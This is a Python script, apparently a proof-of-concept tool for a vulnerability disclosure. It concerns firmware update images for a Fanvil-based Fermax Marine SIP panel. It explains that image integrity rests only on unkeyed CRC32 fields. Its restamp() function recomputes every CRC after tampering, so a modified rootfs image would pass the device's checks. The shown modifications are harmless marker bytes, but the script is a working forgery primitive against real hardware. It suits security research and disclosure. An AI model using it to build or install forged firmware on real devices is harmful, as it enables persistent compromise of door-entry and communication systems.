#!/usr/bin/env python3
"""Fanvil '.z' OTA image helper for B15-01 (Fermax Marine SIP Panel 2.12.44.5.8).

The whole "signature" of an image is three plain CRC32 values (verified against
libota.so: ota_CrcTypeHdr @0x58d5, ota_CrcBinHdr @0x58f5, ota_ProgramBin @0x4d9c):

  0x000  16 B  magic  "+<_>)<(>*<&>^<%>"            (ota-upgrade-cgi basePacketHeaderCheck)
  0x010  0x40 B  packet header (product id, "winline", ...)
  0x040  0x20 B  "BINN" header (version nibbles, CGI version gate)
  0x060  12 B  TypeHdr {magic=0x7d9f8001, type=0, crc32}      crc = crc32_noinv(bswap(hdr[0:8]))
  0x06c  0x108 B BinHdr = 11 x {crc32, size, id} (big-endian) + date @+0x84
                 hdr crc @+0x104 = crc32_noinv(bswap(entries) + rest[0:0x104])
  0x174  payload entries, back to back; entry[i].crc = crc32_noinv(payload bytes)
         (entry crc is compared by the updater only AFTER the bytes were written to flash)

crc32_noinv = standard reflected CRC-32 (poly 0xEDB88320), init 0xFFFFFFFF, no final XOR
            = zlib.crc32(data) ^ 0xFFFFFFFF.

usage:
  craft.py info   <file.z>
  craft.py make   <orig.z> <outdir>      # writes the test images used by the PoC
"""
import sys, struct, zlib, hashlib, os

MAGIC = b'+<_>)<(>*<&>^<%>'
TYPE, BIN, DATA = 0x60, 0x6c, 0x174
noinv = lambda b: zlib.crc32(b) ^ 0xFFFFFFFF
bswap = lambda b: b''.join(b[i:i + 4][::-1] for i in range(0, len(b), 4))


def entries(d):
    out, off = [], DATA
    for i in range(11):
        crc, size, nid = struct.unpack('>III', d[BIN + 12 * i: BIN + 12 * i + 12])
        if size == 0:
            break
        out.append((i, off, size, crc, nid))
        off += size
    return out


def type_crc(d):
    return noinv(bswap(d[TYPE:TYPE + 8]))


def bin_crc(d):
    return noinv(bswap(d[BIN:BIN + 11 * 12]) + d[BIN + 11 * 12: BIN + 0x104])


def data_crc(d, off, size):
    return noinv(d[off:off + size])


def restamp(d):
    d = bytearray(d)
    # order matters on the device: the entry crc fields live inside the 0x104 bytes covered by the
    # header crc (ota_ntoh_BinHdr swaps them, ota_CrcBinHdr then runs over the swapped buffer)
    for i, off, size, crc, nid in entries(d):
        struct.pack_into('>I', d, BIN + 12 * i, data_crc(d, off, size))
    struct.pack_into('>I', d, TYPE + 8, type_crc(d))
    struct.pack_into('>I', d, BIN + 0x104, bin_crc(d))
    return bytes(d)


def info(path):
    d = open(path, 'rb').read()
    be = lambda o: struct.unpack('>I', d[o:o + 4])[0]
    print('file          %s (%d bytes)' % (os.path.basename(path), len(d)))
    print('sha256        %s' % hashlib.sha256(d).hexdigest())
    print('magic         %s' % d[0:16])
    print('TypeHdr       magic=%08x type=%08x crc=%08x' % (be(TYPE), be(TYPE + 4), be(TYPE + 8)))
    print('  crc32_noinv(TypeHdr[0:8] dword-swapped) = %08x  %s' % (
        type_crc(d), 'OK' if type_crc(d) == be(TYPE + 8) else 'BAD'))
    print('  crc32_noinv(BinHdr[0:0x104])             = %08x  %s (stored %08x)' % (
        bin_crc(d), 'OK' if bin_crc(d) == be(BIN + 0x104) else 'BAD', be(BIN + 0x104)))
    for i, off, size, crc, nid in entries(d):
        c = data_crc(d, off, size)
        print('  entry%d id=%-3d off=0x%07x size=0x%07x crc32_noinv(payload)=%08x  %s (stored %08x)' % (
            i, nid, off, size, c, 'OK' if c == crc else 'BAD', crc))


def make(src, outdir):
    os.makedirs(outdir, exist_ok=True)
    orig = open(src, 'rb').read()
    assert orig[0:16] == MAGIC and type_crc(orig) == struct.unpack('>I', orig[TYPE + 8:TYPE + 12])[0]
    rootfs_off = entries(orig)[1][1]            # squashfs superblock of the rootfs (fs1)
    files = {}

    def tamper(d):
        """Attacker changes: (1) build date string in BinHdr, (2) squashfs mkfs_time of the rootfs payload."""
        d = bytearray(d)
        assert d[0xf0:0xf0 + 24] == b'Mon Jan 22 10:22:09 2024'
        d[0xf0:0xf0 + 24] = b'TAMPERED-BY-ATTACKER!!!!'[:24]
        assert d[rootfs_off:rootfs_off + 4] == b'hsqs'
        struct.pack_into('<I', d, rootfs_off + 8, 0xdeadbeef)      # squashfs superblock mkfs_time
        return bytes(d)

    t = tamper(orig)
    files['t2_orig.z'] = orig                                     # untouched vendor image
    files['t3_tampered_stale_crc.z'] = t                          # modified, CRC fields left as shipped
    files['t4_tampered_restamped.z'] = restamp(t)                 # modified, CRC32 fields recomputed
    # sanity: a correct restamp must reproduce every CRC field of the vendor image when run on the original
    assert restamp(orig) == orig, 'restamp() does not round-trip the vendor image'
    for name, blob in files.items():
        with open(os.path.join(outdir, name), 'wb') as f:
            f.write(blob)
        print('%-30s %8d bytes  sha256=%s' % (name, len(blob), hashlib.sha256(blob).hexdigest()))
    print('vendor image round-trips through restamp() unchanged:', restamp(orig) == orig)
    diff = [i for i in range(len(orig)) if orig[i] != t[i]]
    print('bytes changed by the attacker: %d at offsets %s ... %s' % (len(diff), [hex(x) for x in diff[:6]], hex(diff[-1])))


if __name__ == '__main__':
    if sys.argv[1] == 'info':
        info(sys.argv[2])
    elif sys.argv[1] == 'make':
        make(sys.argv[2], sys.argv[3])
    else:
        sys.exit(__doc__)
